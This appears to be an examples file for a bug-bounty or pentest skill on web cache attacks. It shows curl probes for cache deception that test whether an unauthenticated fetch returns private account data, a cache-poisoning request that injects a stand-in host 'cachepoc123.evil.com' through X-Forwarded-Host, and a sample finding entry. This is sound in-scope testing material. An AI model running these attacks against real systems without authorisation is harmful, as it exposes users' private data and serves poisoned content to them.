# cache-attacks — Examples

Target `app.target.com` in scope (Cloudflare in front, per tech-fingerprint).

## Example 1 — Deception probe

```bash
D=target.com
# auth'd private page, then variant
curl -s -D - -o /dev/null -b 'session=you' "https://app.$D/account" | grep -iE 'cf-cache-status|cache-control'
curl -s -D - -o /dev/null -b 'session=you' "https://app.$D/account/x.css" | grep -iE 'cf-cache-status'
# unauthenticated fetch of the variant:
curl -s -D - "https://app.$D/account/x.css" | grep -iE 'HTTP/|cf-cache-status|email|name' | head -5
```

## Example 2 — Poisoning via unkeyed header

```bash
# baseline
curl -s -D - -o /dev/null "https://app.$D/" | grep -i cf-cache-status
# inject marker via X-Forwarded-Host on a cacheable page
curl -s -D - -o /dev/null -H 'X-Forwarded-Host: cachepoc123.evil.com' "https://app.$D/"
# clean re-request
curl -s -D - "https://app.$D/" | grep -iE 'cf-cache-status|cachepoc123'
```

## Example 3 — Lead entry

```json
{ "host": "app.target.com", "class": "cache", "detail": "poisoning via unkeyed X-Forwarded-Host; marker served to clean sessions",
  "proof": "HIT with marker on 2nd request", "severity_hint": "high (gadget-dependent)" }
```

Log to `cache-leads.json` + `notes/session-<date>.md`.
